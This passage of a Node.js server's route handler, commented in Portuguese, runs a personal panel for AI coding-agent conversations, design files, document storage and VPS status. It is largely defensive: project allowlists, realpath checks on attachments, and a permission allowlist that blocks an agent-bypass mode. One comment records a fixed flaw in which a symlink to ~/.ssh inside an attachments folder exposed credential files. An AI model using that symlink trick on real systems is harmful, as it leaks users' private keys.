     nunca de um caminho livre vindo da tela. `organizar` { projeto, texto, respostas?: [{pergunta, resposta}] } é consultada
     de novo a cada 3 s até vir `ideia`+`partes` ou `escolhas`; `gravar` { projeto, texto, ideia, partes, lugar, respostas? }
     devolve { id, filhas }. */
  if (url.pathname === '/api/ideia/organizar' && req.method === 'POST') {
    return comCorpoAsync(req, res, 3e4, async ({ projeto, texto, respostas }) => {
      const dir = cwdDoProjeto(String(projeto || ''), null)
      if (!dir) throw new Error('projeto não encontrado')
      return (await import('./ideiaEntrada.mjs')).organizar(dir, texto, { respostas })
    })
  }
  if (url.pathname === '/api/ideia/gravar' && req.method === 'POST') {
    return comCorpoAsync(req, res, 1e5, async ({ projeto, texto, ideia, partes, lugar, respostas }) => {
      const dir = cwdDoProjeto(String(projeto || ''), null)
      if (!dir) throw new Error('projeto não encontrado')
      return (await import('./ideiaEntrada.mjs')).gravar(dir, { texto, ideia, partes, lugar, respostas })
    })
  }
  if (url.pathname === '/api/backlog/aprovar' && req.method === 'POST') {
    return comCorpoAsync(req, res, 4e3, async (b) => (await import('./provas.mjs')).aprovar(b, { raizes: findProjects() }))
  }
  /* CC-557: a fila do agente de um projeto (especificação primeiro). */
  if (url.pathname === '/api/backlog/fila') {
    const raiz = url.searchParams.get('raiz')
    if (!findProjects().includes(raiz)) return send(res, 404, { error: 'projeto desconhecido' })
    import('./backlog.mjs').then((B) => {
      const { itens, existe } = B.ler(path.join(raiz, 'docs', 'backlog.jsonl'))
      if (!existe) return send(res, 200, { existe: false })
      const f = B.filaDoAgente(itens, { sprint: B.sprintAtualIds(raiz) })
      const curto = (xs) => ({ n: xs.length, itens: xs.slice(0, 5).map((x) => ({ id: x.id, titulo: x.titulo })) })
      return send(res, 200, { existe: true, sozinho: curto(f.sozinho), semEspec: curto(f.semEspec), dele: curto(f.dele) })
    }).catch((e) => send(res, 500, { error: String(e.message || e) }))
    return
  }
  /* CC-666, o Armário: gavetas, arquivos e a documentação dos projetos. As
     notas continuam em /api/notes, com a gaveta como campo. */
  if (url.pathname === '/api/armario') {
    import('./armario.mjs').then((A) => {
      if (req.method !== 'POST') return send(res, 200, A.listar())
      /* 21 MB de corpo: o arquivo de até 15 MB chega em base64, que cresce um terço. */
      return comCorpo(req, res, 21e6, (b) => {
        if (b.acao === 'gaveta-criar') return A.criarGaveta(b.nome)
        if (b.acao === 'gaveta-renomear') return A.renomearGaveta(b.id, b.nome)
        if (b.acao === 'gaveta-apagar') return A.apagarGaveta(b.id)
        if (b.acao === 'arquivo-subir') return A.subirArquivo(b)
        if (b.acao === 'arquivo-apagar') return A.apagarArquivo(b.id)
        if (b.acao === 'arquivo-mover') return A.moverArquivo(b.id, b.gaveta)
        if (b.acao === 'arquivo-projeto') return A.projetoDoArquivo(b.id, b.projeto) // CC-709
        return { ok: false, erro: 'ação desconhecida' }
      })
    }).catch((e) => send(res, 500, { error: String(e.message || e) }))
    return
  }
  if (url.pathname === '/api/armario/arquivo') {
    import('./armario.mjs').then((A) => {
      const a = A.arquivoParaServir(url.searchParams.get('id'))
      if (!a) return send(res, 404, { error: 'arquivo não existe' })
      res.writeHead(200, { 'content-type': a.mime, 'content-length': a.bytes, 'content-disposition': `inline; filename="${encodeURIComponent(a.nome)}"`, 'content-security-policy': "default-src 'none'; style-src 'unsafe-inline'", 'cache-control': 'private, max-age=3600' })
      fs.createReadStream(a.caminho).pipe(res)
    }).catch((e) => send(res, 500, { error: String(e.message || e) }))
    return
  }
  /* CC-712, o contexto do Coderoom: arquivos do projeto (os principais e a
     lista do "@") e os comandos e skills (a lista do "/"). Só leitura, e só
     projeto que a máquina conhece. */
  if (url.pathname === '/api/coderoom/arquivos' || url.pathname === '/api/coderoom/comandos') {
    import('./coderoomCtx.mjs').then(async (C) => {
      const raiz = url.searchParams.get('raiz') || ''
      if (raiz && !findProjects().includes(raiz)) return send(res, 404, { error: 'projeto desconhecido' })
      if (url.pathname.endsWith('/comandos')) return send(res, 200, { comandos: C.comandosDe(raiz || null) })
      if (!raiz) return send(res, 400, { error: 'falta o projeto' })
      return send(res, 200, await C.arquivosDe(raiz))
    }).catch((e) => send(res, 500, { error: String(e.message || e) }))
    return
  }
  if (url.pathname === '/api/armario/docs') {
    import('./armario.mjs').then((A) => {
      const raiz = url.searchParams.get('raiz'); const rel = url.searchParams.get('caminho')
      if (!findProjects().includes(raiz)) return send(res, 404, { error: 'projeto desconhecido' })
      if (!rel) return send(res, 200, { docs: A.docsDe(raiz) })
      const texto = A.lerDoc(raiz, rel)
      return send(res, texto == null ? 404 : 200, texto == null ? { error: 'documento não existe' } : { caminho: rel, texto })
    }).catch((e) => send(res, 500, { error: String(e.message || e) }))
    return
  }
  /* CC-658 (#design-editar): trocar cor, fonte ou regra grava no arquivo de design do projeto, com cópia guardada no abrigo. */
  if (url.pathname === '/api/design/editar' && req.method === 'POST') {
    return comCorpoAsync(req, res, 4e3, async ({ raiz, acao, nome, de, para, texto }) => {
      if (!findProjects().includes(raiz)) return { ok: false, erro: 'projeto desconhecido' }
      const D = await import('./design.mjs')
      if (acao === 'cor') return D.editarCor(raiz, { nome: nome || null, de: de || null, para })
      if (acao === 'fonte') return D.editarFonte(raiz, { de, para })
      if (acao === 'regra') return D.acrescentarRegra(raiz, texto)
      return { ok: false, erro: 'ação desconhecida' }
    })
  }
  /* CC-655 (#design-telas): as telas desenhadas, com versões e o voto de cada uma. Ler também atualiza o baralho
     "design" das cartas; fotografar é pedido da tela, uma versão por vez, nunca por temporizador. */
  if (url.pathname === '/api/design/telas' && req.method === 'GET') {
    const raiz = url.searchParams.get('raiz')
    if (!findProjects().includes(raiz)) return send(res, 404, { error: 'projeto desconhecido' })
    return import('./designTelas.mjs').then((T) => { const r = T.sincronizar(raiz); global.__cartasCache = null; send(res, 200, { telas: r.lista, erro: r.erro || null }) })
      .catch((e) => send(res, 500, { error: String(e.message || e) }))
  }
  if (url.pathname === '/api/design/fotografar' && req.method === 'POST') {
    return comCorpoAsync(req, res, 1e3, async ({ raiz, tela, n }) => {
      if (!findProjects().includes(raiz)) return { ok: false, erro: 'projeto desconhecido' }
      const T = await import('./designTelas.mjs')
      const r = await T.fotografarVersao(raiz, String(tela || ''), Number(n))
      global.__cartasCache = null
      return r.ok ? { ok: true, telas: r.lista } : { ok: false, erro: r.erro }
    })
  }
  /* CC-656 (#design-mural): o mural de referências de um projeto, guardado dentro dele (docs/design). */
  if (url.pathname === '/api/design/mural') {
    if (req.method === 'POST') {
      return comCorpoAsync(req, res, 17e6, async (b) => {
        if (!findProjects().includes(b.raiz)) return { ok: false, erro: 'projeto desconhecido' }
        const M = await import('./designMural.mjs')
        return b.apagar ? M.apagar(b.raiz, String(b.apagar)) : M.acrescentar(b.raiz, b)
      })
    }
    const raiz = url.searchParams.get('raiz')
    if (!findProjects().includes(raiz)) return send(res, 404, { error: 'projeto desconhecido' })
    return import('./designMural.mjs').then((M) => send(res, 200, { itens: M.lerMural(raiz) })).catch((e) => send(res, 500, { error: String(e.message || e) }))
  }
  /* CC-657 (#design-comparar): o antes e depois do site, das duas últimas rodadas de fotos do Coderoom do projeto. */
  if (url.pathname === '/api/design/comparar' && req.method === 'GET') {
    const raiz = url.searchParams.get('raiz')
    if (!findProjects().includes(raiz)) return send(res, 404, { error: 'projeto desconhecido' })
    return import('./designTelas.mjs').then(async (T) => {
      const comp = await T.comparacao(raiz)
      T.comparacaoNoDeck(raiz, comp); global.__cartasCache = null
      send(res, 200, { comparacao: comp, voto: comp ? T.votosDoDeck(raiz).get(comp.carta) || null : null })
    }).catch((e) => send(res, 500, { error: String(e.message || e) }))
  }
  /* CC-654, área de design 1/4: identidade de cada projeto, só leitura. */
  if (url.pathname === '/api/design') {
    import('./design.mjs')
      .then((D) => {
        const raiz = url.searchParams.get('raiz')
        if (!raiz) return send(res, 200, { projetos: D.listar() })
        if (!findProjects().includes(raiz)) return send(res, 404, { error: 'projeto desconhecido' })
        return send(res, 200, D.identidade(raiz))
      })
      .catch((e) => send(res, 500, { error: String(e.message || e) }))
    return
  }
  if (url.pathname === '/api/design/arquivo') {
    Promise.all([import('./design.mjs'), import('./designMural.mjs')]).then(([D, M]) => {
      const raizA = url.searchParams.get('raiz'), relA = url.searchParams.get('caminho')
      // CC-656: a mesma rota serve as imagens do mural, só de dentro de docs/design/mural
      const alvo = D.caminhoDeMarca(raizA, relA) || (findProjects().includes(raizA) ? M.caminhoDaImagem(raizA, relA) : null)
      if (!alvo) return send(res, 404, { error: 'arquivo não servido' })
      const tipo = { svg: 'image/svg+xml', png: 'image/png', webp: 'image/webp', jpg: 'image/jpeg', jpeg: 'image/jpeg' }[alvo.split('.').pop().toLowerCase()]
      fs.readFile(alvo, (err, dado) => {
        if (err) return send(res, 404, { error: 'arquivo não servido' })
        /* SVG de projeto pode ter script: a política impede que ele rode aqui. */
        res.writeHead(200, { 'content-type': tipo, 'content-security-policy': "default-src 'none'; style-src 'unsafe-inline'", 'cache-control': 'max-age=300' })
        res.end(dado)
      })
    }).catch((e) => send(res, 500, { error: String(e.message || e) }))
    return
  }
  if (url.pathname === '/api/decisao/parar' && req.method === 'POST') {
    return comCorpoAsync(req, res, 1e3, ({ conversa }) => {
      /* O botão "parar" do cartão é o mesmo nas duas famílias, e o prefixo é o
         que diz para quem ele manda o Esc. */
      if (String(conversa || '').startsWith(GATE_CONV)) return pararGate(conversa.slice(GATE_CONV.length))
      // CC-1060 M6: sessão de outra máquina (o PC): o Esc vai na fila dela, como a tecla do painel "a conversa"
      const longe = maquinaDaConversa(conversa)
      if (longe) return pedirMensagem({ paraMaquina: longe, conversa, tecla: 'parar', de: origemLocal()?.nome || null })
      return pararSessao({ conversa })
    })
  }
  /* CC-1052: parar (Esc) e trocar de modo (Shift+Tab) pelo painel "a conversa". Lista fechada de teclas. */
  if (url.pathname === '/api/decisao/tecla' && req.method === 'POST') {
    return comCorpoAsync(req, res, 1e3, ({ conversa, tecla, alvo }) => {
      /* CC-1060: sessão de outra máquina: a tecla vai na fila dela. Só parar e
         trocar modo de um em um; escolher um modo pelo nome continua só aqui. */
      const longe = !alvo && maquinaDaConversa(conversa)
      if (longe) return pedirMensagem({ paraMaquina: longe, conversa, tecla, de: origemLocal()?.nome || null })
      return teclaSessao({ conversa, tecla, alvo: alvo || null })
    })
  }
  if (url.pathname === '/api/decisao/mensagem' && req.method === 'POST') {
    return comCorpoAsync(req, res, 2e4, async ({ conversa, texto }) => {
      /* Responder pelo cartão de uma sessão do coderoom, pedido dele: o campo
         de mensagem aparece igual ao do Claude Code.
         O AGENTE e o MODELO não vêm da tela de propósito: a conversa já guarda
         a escolha dele, e mandar o padrão aqui trocaria o agente no meio da
         conversa (o que ele pediu para não acontecer em 28/09). Sem os dois, o
         gate usa o que está gravado. */
      if (String(conversa || '').startsWith(GATE_CONV)) {
        const id = String(conversa).slice(GATE_CONV.length)
        const cab = lerCabecalhoGate(id)
        if (!cab) return { ok: false, erro: 'essa conversa do coderoom não existe mais' }
        return responderGate(id, { texto: String(texto || ''), agente: cab.estado?.agente || cab.agentePadrao || 'agy' })
      }
      /* CC-1131: sessão do Codex desta máquina (id inteiro): vai pelo `codex queue --resume`. A de outra máquina cai
         no ramo de baixo e desce pela fila, como a do Claude. */
      const C = await import('./codex.mjs').catch(() => null)
      if (C?.arquivoCodex(conversa)) return C.responderCodex(String(conversa), texto)
      /* CC-1060: sessão de outra máquina: a mensagem vai na fila dela, e o
         painel de lá digita no terminal onde a sessão mora. */
      const longe = maquinaDaConversa(conversa)
      if (longe) {
        const r = pedirMensagem({ paraMaquina: longe, conversa, texto, de: origemLocal()?.nome || null })
        return r.ok ? { ...r, aviso: `mandei para ${longe}; chega em poucos segundos` } : r
      }
      let r = await mensagemDecisao({ conversa, texto })
      /* CC-1120: recusada só por não estar num terminal do painel (app do desktop, terminal próprio)? Com o ouvido
         vivo, vai pela caixa da sessão. Sessão fechada e os outros motivos seguem recusados como antes. */
      if (r && !r.ok && !r.fechada && /não está num terminal/.test(r.erro || '')) {
        const sessao = ouvidoVivo(conversa)
        if (sessao) r = gravarCaixa(sessao, texto)
      }
      if (r && r.ok) marcarRespondidaHist(String(conversa || '').slice(0, 8))
      return r
    })
  }

  if (url.pathname === '/api/gate/parar' && req.method === 'POST') {
    return comCorpo(req, res, 1e3, ({ id }) => pararGate(id))
  }

  /* CC-699: troca a permissão da conversa. Só três valores, de propósito: o
     texto vira argumento do agente, e valor livre aqui seria ele escolhendo
     `bypassPermissions` por um campo de formulário. CC-1043: `plano` (o Claude
     só lê e propõe) entrou; bypass e auto continuam recusados. */
  if (url.pathname === '/api/gate/permissao' && req.method === 'POST') {
    return comCorpo(req, res, 1e3, ({ id, permissao }) => {
      if (!id) throw new Error('preciso saber qual conversa')
      /* 'bypass' NUNCA entra por aqui (test-coderoom-app.mjs guarda isso): qualquer tela alcança esta rota. O maestro
         no modo Regente grava a permissão direto no cabeçalho, por gravarCabecalho, que só processo local alcança (CC-1068). */
      if (!['acceptEdits', 'pergunteAntes', 'plano'].includes(permissao)) throw new Error('permissão desconhecida')
      /* Conferir ANTES: gravar num id que não existe criaria uma conversa fantasma. */
      if (!conversaAoVivoGate(String(id))) throw new Error('conversa não encontrada')
      gravarCabecalhoGate(String(id), { permissao })
      return { ok: true, permissao }
    })
  }

  /* CC-728: agente e modelo que respondem nesta conversa, trocados de fora do
     Coderoom (pelo cartão em Sessões). Modelo vazio volta ao padrão do agente. */
  if (url.pathname === '/api/gate/agente' && req.method === 'POST') {
    return comCorpo(req, res, 1e3, ({ id, agente, modelo }) => {
      if (!id) throw new Error('preciso saber qual conversa')
      if (!['claude', 'opencode', 'agy', 'api'].includes(agente)) throw new Error('agente desconhecido')
      const cab = lerCabecalhoGate(String(id))
      if (!cab) throw new Error('conversa não encontrada')
      const modelos = { ...(cab.modelos || {}) }
      if (modelo) modelos[agente] = String(modelo).slice(0, 120); else delete modelos[agente]
      gravarCabecalhoGate(String(id), { agentePadrao: agente, modelos })
      return { ok: true, agente, modelo: modelo || null }
    })
  }

  /* CC-755: quem revisa no Coderoom (padrão e reserva) e a revisão visual
     automática. Vale para todas as conversas. */
  if (url.pathname === '/api/gate/revisor' && req.method === 'GET') return send(res, 200, revisorDe())
  if (url.pathname === '/api/gate/revisor' && req.method === 'POST') {
    return comCorpo(req, res, 2e3, (b) => ({ ok: true, ...setRevisor(b || {}) }))
  }

  /* CC-797: o login de teste do projeto desta conversa, para as fotos */
  if (url.pathname === '/api/gate/acesso' && req.method === 'GET') {
    const cwd = lerCabecalhoGate(url.searchParams.get('id') || '')?.cwd
    return send(res, 200, { acesso: acessoTesteDe(cwd) })
  }
  if (url.pathname === '/api/gate/acesso' && req.method === 'POST') {
    return comCorpo(req, res, 1e3, ({ id, usuario, senha }) => ({ ok: true, acesso: setAcessoTeste(lerCabecalhoGate(id || '')?.cwd, { usuario, senha }) }))
  }

  /* CC-727: renomear a conversa. `tituloDele` impede o nome automático de
     passar por cima do nome que ele deu. */
  if (url.pathname === '/api/gate/renomear' && req.method === 'POST') {
    return comCorpo(req, res, 1e3, ({ id, titulo }) => {
      const t = String(titulo || '').replace(/\s+/g, ' ').trim().slice(0, 80)
      if (!id || !t) throw new Error('preciso da conversa e do nome')
      if (!lerCabecalhoGate(String(id))) throw new Error('conversa não encontrada')
      gravarCabecalhoGate(String(id), { titulo: t, tituloDele: true })
      return { ok: true, titulo: t }
    })
  }

  /* CC-716: modo do opencode na conversa, "flash" (rápido, sem memória) ou
     "normal" (com memória). Nomes dele. */
  if (url.pathname === '/api/gate/opencode-modo' && req.method === 'POST') {
    return comCorpo(req, res, 1e3, ({ id, modo }) => {
      if (!id) throw new Error('preciso saber qual conversa')
      if (!['flash', 'normal', 'avulso'].includes(modo)) throw new Error('modo desconhecido')
      if (!conversaAoVivoGate(String(id))) throw new Error('conversa não encontrada')
      gravarCabecalhoGate(String(id), { opencodeModo: modo })
      return { ok: true, modo }
    })
  }

  /* Apaga uma conversa. Devolve `achou: false` quando não havia nada, em vez de
     dizer que apagou: "apaguei" sem ter apagado é a mentira mais fácil de
     contar aqui, porque some justamente o que se usaria para conferir. */
  if (url.pathname === '/api/gate/apagar' && req.method === 'POST') {
    return comCorpo(req, res, 1e3, ({ id }) => {
      if (!id) throw new Error('preciso saber qual conversa')
      pararGate(id)
      return removerGate(id)
    })
  }

  if (url.pathname === '/api/gate/arquivar' && req.method === 'POST') {
    return comCorpo(req, res, 1e3, ({ id, arquivar }) => {
      if (!id) throw new Error('preciso saber qual conversa')
      return gravarCabecalhoGate(id, { arquivada: !!arquivar })
    })
  }

  /* Escreve um aviso do PAINEL na conversa, sem chamar agente nenhum.
     Existe porque registrar "o modo mudou" pela rota de mensagem dispararia um
     turno, e ele pagaria um agente para ler um recado do próprio painel. */
  /* CC-849 (Nisaba): o pedido vai para o maestro, pelo celular. O maestro
     planeja, divide em micro tarefas, roda cada uma numa conversa limpa e
     escreve o andamento NESTA conversa (--avisar). Sobe solto e a rota volta
     na hora: a fila leva minutos.
     Medido em 02/10: o maestro SOBREVIVE ao religar do painel (sobe solto). Para
     parar uma rodada é preciso matar o processo; o estado fica no backlog e
     `--continuar` retoma de onde parou. */
  if (url.pathname === '/api/gate/maestro' && req.method === 'POST') {
    return comCorpo(req, res, 1e5, ({ id, texto }) => {
      if (!id || !String(texto || '').trim()) throw new Error('preciso da conversa e do pedido')
      const cwd = lerCabecalhoGate(id)?.cwd
      if (!cwd) throw new Error('esta conversa não tem pasta de projeto')
      // CC-854: Nisaba desligado neste projeto (tela Projetos) = o maestro não roda aqui
      if (!moduloLigado('nisaba', projetoDe(cwd))) throw new Error(`o Nisaba está desligado em ${projetoDe(cwd)}: religue na tela Projetos para mandar pedido ao maestro`)
      acrescentarGate(id, { tipo: 'dele', texto: String(texto) })
      const log = path.join(os.homedir(), 'logs', `maestro-${id}.log`)
      fs.mkdirSync(path.dirname(log), { recursive: true })
      const fd = fs.openSync(log, 'a')
      const filho = spawn(process.execPath, [fileURLToPath(new URL('./maestro.mjs', import.meta.url)), '--pasta', cwd, '--avisar', id, String(texto)], { cwd, detached: true, stdio: ['ignore', fd, fd] })
      filho.on('error', () => { /* sem node, o aviso abaixo fica sem continuação, e o log diz */ })
      filho.unref(); fs.closeSync(fd)
      return { evento: acrescentarGate(id, { tipo: 'sistema', texto: 'Mandei para o maestro: ele planeja com o Antigravity, divide em micro tarefas e confere cada uma com o robô. O andamento aparece aqui.' }) }
    })
  }

  if (url.pathname === '/api/gate/nota' && req.method === 'POST') {
    return comCorpo(req, res, 2e4, ({ id, texto, acoes, fotos }) => {
      if (!id || !String(texto || '').trim()) throw new Error('preciso da conversa e do texto')
      /* CC-867: a pergunta do arquiteto chega com uma opção por botão. Só passa
         botão de resposta ao arquiteto (ficha no formato XX-000), nada mais.
         CC-894: a descrição, a marca de múltipla e o "só texto" também passam: antes eram descartados aqui,
         e a explicação de cada opção nunca chegou à tela do Coderoom. */
      const botoes = (Array.isArray(acoes) ? acoes : []).slice(0, 6)
        .filter((a) => a && /^[A-Z]{2,4}-\d{1,5}$/.test(String(a.arquiteto || '')) && String(a.rotulo || '').trim())
        .map((a) => ({ rotulo: String(a.rotulo).slice(0, 120), arquiteto: String(a.arquiteto),
          ...(a.descricao ? { descricao: String(a.descricao).slice(0, 140) } : {}), ...(a.multipla === true ? { multipla: true } : {}), ...(a.soTexto === true ? { soTexto: true } : {}) }))
      /* CC-894: fotos do app para a revisão. Só vale arquivo que mora na pasta de anexos DESTA conversa
         (caminho real, depois de seguir atalhos): é a mesma pasta que a tela sabe servir, e nada fora dela. */
      let anexadas = []
      if (Array.isArray(fotos) && fotos.length) {
        try {
          const raiz = fs.realpathSync(path.join(lerCabecalhoGate(id)?._onde || '', `${id}.anexos`)) + path.sep
          anexadas = fotos.slice(0, 12).map(String).filter((f) => { try { return fs.realpathSync(f).startsWith(raiz) } catch { return false } })
        } catch { anexadas = [] }
      }
      return { evento: acrescentarGate(id, { tipo: 'sistema', texto: String(texto), ...(botoes.length ? { acoes: botoes } : {}), ...(anexadas.length ? { fotos: anexadas } : {}) }) }
    })
  }

  /* CC-867: o botão de uma pergunta do arquiteto (ver `responderArquiteto`). */
  if (url.pathname === '/api/arquiteto/responder' && req.method === 'POST') {
    return comCorpoAsync(req, res, 8e3, ({ id, ficha, escolha, escolhas, extra }) => {
      /* o formulário manda as opções marcadas e o campo extra, que vale junto
         (uma opção sozinha chega com o rótulo exato, que a entrevista reconhece) */
      const marcadas = (Array.isArray(escolhas) ? escolhas : []).map((x) => String(x).trim()).filter(Boolean)
      const txt = String(extra || '').trim()
      // CC-902: sem texto extra vai o ARRAY (rótulo com vírgula não se confunde); com extra segue a string, que o arquiteto separa pelos rótulos oferecidos
      const resposta = marcadas.length && !txt ? marcadas : marcadas.length ? marcadas.join(', ') + '. ' + txt : (txt || String(escolha || ''))
      return responderArquiteto(id, ficha, resposta, txt)
    })
  }

  /* CC-1070: o que a sessão fez de verdade (últimos turnos gravados pelo confere-omissao) e quantas conversas
     `claude -p` nasceram nas últimas 24 h na pasta. O bloco da conversa (Coderoom) chama. */
  if (url.pathname === '/api/registro' && req.method === 'GET') {
    const raiz = url.searchParams.get('cwd') ? cwdDoProjeto(url.searchParams.get('cwd'), url.searchParams.get('projeto') || null) : null
    return import('./registroTurno.mjs').then((R) => {
      send(res, 200, { ok: true, turnos: R.lerTurnos(url.searchParams.get('sessao') || '', 8), robos: R.robosDaPasta(raiz) })
    })
  }

  /* CC-1068: liga e desliga o modo Regente do arquiteto (decide no lugar dele pelo caderno de regras, e não para).
     GET devolve o estado e as últimas 5 linhas de cada caderno. A tela Projetos chama (M4). */
  if (url.pathname === '/api/regente' && req.method === 'GET') {
    const raiz = cwdDoProjeto(url.searchParams.get('cwd'), url.searchParams.get('projeto') || null)
    if (!raiz) return send(res, 200, { ok: false, error: 'projeto não encontrado' })
    return import('./regente.mjs').then((R) => {
      const ultimas = (f) => { try { return fs.readFileSync(f, 'utf8').split(/\r?\n/).filter((l) => l.startsWith('- ')).slice(-5) } catch { return [] } }
      send(res, 200, { ok: true, ...R.ler(raiz), regras: { projeto: ultimas(R.arquivoRegras(raiz)), geral: ultimas(R.arquivoRegrasGeral()) } })
    })
  }
  if (url.pathname === '/api/regente' && req.method === 'POST') {
    return comCorpoAsync(req, res, 2e3, async ({ cwd, projeto, ligado, risco }) => {
      const raiz = cwdDoProjeto(cwd, projeto || null)
      if (!raiz) throw new Error('projeto não encontrado')
      const R = await import('./regente.mjs')
      if (ligado !== true) return { estado: R.desligar(raiz) }
      if (!moduloLigado('nisaba', projetoDe(raiz))) throw new Error(`o Nisaba está desligado em ${projetoDe(raiz)}: religue na tela Projetos`)
      const estado = R.ligar(raiz, { risco: risco === true })
      // ao ligar, o primeiro passo sai já, se não há obra rodando nem pergunta esperando por ele
      const Ar = await import('./arquiteto.mjs')
      let disparou = false
      if (!obraRodando(raiz) && !Ar.perguntaDoArquiteto(raiz)) {
        const titulo = `Arquiteto · ${path.basename(raiz).replace(/^(VPS|PC)_/i, '')}`
        const conversa = listarGate().find((c) => c.titulo === titulo && path.resolve(c.cwd || '') === path.resolve(raiz)) || criarGate({ titulo, projeto: projeto || path.basename(raiz), cwd: raiz })
        dispararArquiteto(raiz, conversa.id, ['--passo'])
        acrescentarGate(conversa.id, { tipo: 'sistema', texto: 'Regente ligado: ele decide pelo caderno de regras e avisa aqui. Corrija escrevendo "regra: ..." ou "geral: ...".' })
        disparou = true
      }
      return { estado, disparou }
    })
  }

  /* #produto, CC-902: começa a criação de produto. Acha (ou cria) a conversa "Arquiteto · <projeto>" e sobe o
     arquiteto, que pergunta a entrevista e depois as perguntas do produto. A tela troca o método antes. */
  if (url.pathname === '/api/arquiteto/comecar' && req.method === 'POST') {
    return comCorpoAsync(req, res, 2e3, ({ cwd, projeto }) => {
      const raiz = cwdDoProjeto(cwd, projeto || null)
      if (!raiz) throw new Error('projeto não encontrado')
      if (!moduloLigado('nisaba', projetoDe(raiz))) throw new Error(`o Nisaba está desligado em ${projetoDe(raiz)}: religue na tela Projetos`)
      const nome = path.basename(raiz).replace(/^VPS_/, '')
      const titulo = `Arquiteto · ${nome}`
      const conversa = listarGate().find((c) => c.titulo === titulo && path.resolve(c.cwd || '') === path.resolve(raiz)) || criarGate({ titulo, projeto: projeto || path.basename(raiz), cwd: raiz })
      dispararArquiteto(raiz, conversa.id, ['--passo'])
      acrescentarGate(conversa.id, { tipo: 'sistema', texto: 'Começando a criação do produto: o arquiteto vai fazer as perguntas, uma por vez.' })
      return { conversa: conversa.id }
    })
  }

  /* #produto, CC-902: o mapa do produto do projeto (docs/produto.json), para a seção Produto do inspetor. */
  if (url.pathname === '/api/produto' && req.method === 'GET') {
    const dir = cwdDoProjeto(url.searchParams.get('cwd'), null)
    if (!dir) return send(res, 200, { existe: false })
    const p = lerProduto(dir)
    if (!p) return send(res, 200, { existe: false })
    // CC-922: os requisitos de segurança de cada parte, lidos da última medida (sem rede, sem varrer aqui)
    return import('./segurancaProduto.mjs').then((S) => S.requisitosDoProduto(dir)).catch(() => [])
      .then((seguranca) => send(res, 200, { existe: true, ...p, seguranca }))
  }

  /* CC-922: "medir agora" da seção Produto. Roda a varredura SÓ deste projeto (só leitura, mede os cabeçalhos
     pela rede) e grava o veredito que o portão do pronto lê. Sob clique, nunca em temporizador. */
  if (url.pathname === '/api/produto/seguranca' && req.method === 'POST') {
    return comCorpoAsync(req, res, 2e3, async ({ cwd }) => {
      const dir = cwdDoProjeto(cwd, null)
      if (!dir) return { ok: false, erro: 'projeto não encontrado' }
      const V = await import('../tools/varredura-seguranca/varredura.mjs')
      const S = await import('./segurancaProduto.mjs')
      const nome = path.basename(dir)
      const r = await V.varrerProjeto({ nome, pasta: dir, urls: V.urlsDosProjetos(path.resolve(RAIZ_DO_PAINEL))[nome] || [] })
      if (r.erro) return { ok: false, erro: r.erro }
      const { barra } = S.conferirSeguranca(dir, r)
      return { ok: true, barra, quando: new Date().toISOString() }
    })
  }

  /* CC-277: recebe um arquivo que ele mandou e devolve o caminho no disco.
     O teto é 12 MB porque print de celular moderno passa de 3 MB, e cortar o
     que ele mandou seria o mesmo que não aceitar. */
  /* Serve um anexo já gravado, para a conversa mostrar o print que ele mandou.
     Só entrega o que está DENTRO de uma pasta de anexos do próprio gate: sem
     essa trava, o caminho vindo do navegador leria qualquer arquivo da
     máquina. */
  if (url.pathname === '/api/gate/anexo' && req.method === 'GET') {
    const caminho = path.resolve(url.searchParams.get('caminho') || '')
    if (!/[/\\][a-z0-9-]+\.anexos[/\\]/i.test(caminho) || !fs.existsSync(caminho)) {
      return send(res, 404, { erro: 'anexo não encontrado' })
    }
    /* CC-722, revisão de segurança: um atalho (symlink) dentro de uma pasta de
       anexos apontando para ~/.ssh passava. O caminho REAL também tem que
       estar numa pasta de anexos. */
    let real = ''
    try { real = fs.realpathSync(caminho) } catch { /* some abaixo */ }
    if (!/[/\\][a-z0-9-]+\.anexos[/\\]/i.test(real)) return send(res, 404, { erro: 'anexo não encontrado' })
    const tipos = { '.png': 'image/png', '.jpg': 'image/jpeg', '.jpeg': 'image/jpeg', '.webp': 'image/webp', '.gif': 'image/gif' }
    const tipo = tipos[path.extname(caminho).toLowerCase()] || 'application/octet-stream'
    res.writeHead(200, { 'content-type': tipo, 'cache-control': 'private, max-age=3600' })
    return res.end(fs.readFileSync(caminho))
  }

  if (url.pathname === '/api/gate/anexo' && req.method === 'POST') {
    return comCorpo(req, res, 12e6, ({ id, nome, dados }) => {
      if (!id || !dados) throw new Error('preciso da conversa e do arquivo')
      return guardarAnexoGate(id, { nome, dados })
    })
  }

  if (url.pathname === '/api/gate/rascunho' && req.method === 'POST') {
    return comCorpo(req, res, 1e5, ({ id, texto }) => {
      gravarCabecalhoGate(id, { rascunho: String(texto || '') })
      return { gravado: true }
    })
  }

  // Config de conexão + o último retrato lido. Nunca devolve o caminho da
  // chave: não é segredo, mas não tem por que trafegar pro navegador.
  if (url.pathname === '/api/vps') {
    if (req.method === 'POST') {
      return comCorpo(req, res, 1e4, ({ host, usuario, chave }) => ({ vps: setVpsConfig({ host, usuario, chave }) }))
    }
    const cfg = readConfig()
    return send(res, 200, {
      // CC_VPS_LOCAL=1 conta como configurado mesmo sem host salvo: é o modo
      // local, rodando o painel dentro da própria VPS.
      configurado: vpsConfigurada(),
      host: cfg.vps?.host || null,
      usuario: cfg.vps?.usuario || 'root',
      snapshot: cfg.vpsSnapshot,
      /* O veredito vem pronto do servidor, e não é preferência: os limiares
         (disco em 85%, memória em 90%, 5 reinícios) são regra de negócio e o
         `npm test` prova cada um. Recalcular em JS de navegador daria duas
         verdades para "a VPS está bem?". */
      saude: veredictoVps(cfg.vpsSnapshot),
      secoes: SECOES_VPS,
    })
  }

  // SSH de verdade, só aqui: botão clicado pelo Felipe, nunca timer. Pode
  // demorar (rede + comando remoto), por isso o timeout mais largo.
  if (url.pathname === '/api/vps/atualizar' && req.method === 'POST') {
    return atualizarSnapshot()
      .then((snapshot) => send(res, 200, { ok: true, snapshot, saude: veredictoVps(snapshot) }))
      .catch((e) => send(res, 500, { ok: false, error: String(e.message || e) }))
  }

  // Agenda do Google, por iCal. GET traz os eventos da janela pedida; POST
  // cadastra um calendário. A resposta NUNCA inclui o endereço: ele é a
  // credencial de leitura da agenda, e uma captura de tela do painel vazaria
  // a agenda inteira do Felipe pra quem visse a imagem.
  if (url.pathname === '/api/calendario') {
    if (req.method === 'POST') {
      return comCorpo(req, res, 1e4, (corpo) => {
        const cal = setCalendario(corpo)
        esquecerAgenda() // senão o calendário novo só apareceria 15 min depois
        return { calendario: cal }
      })
    }
    const dias = Number(url.searchParams.get('dias'))
    return agenda({
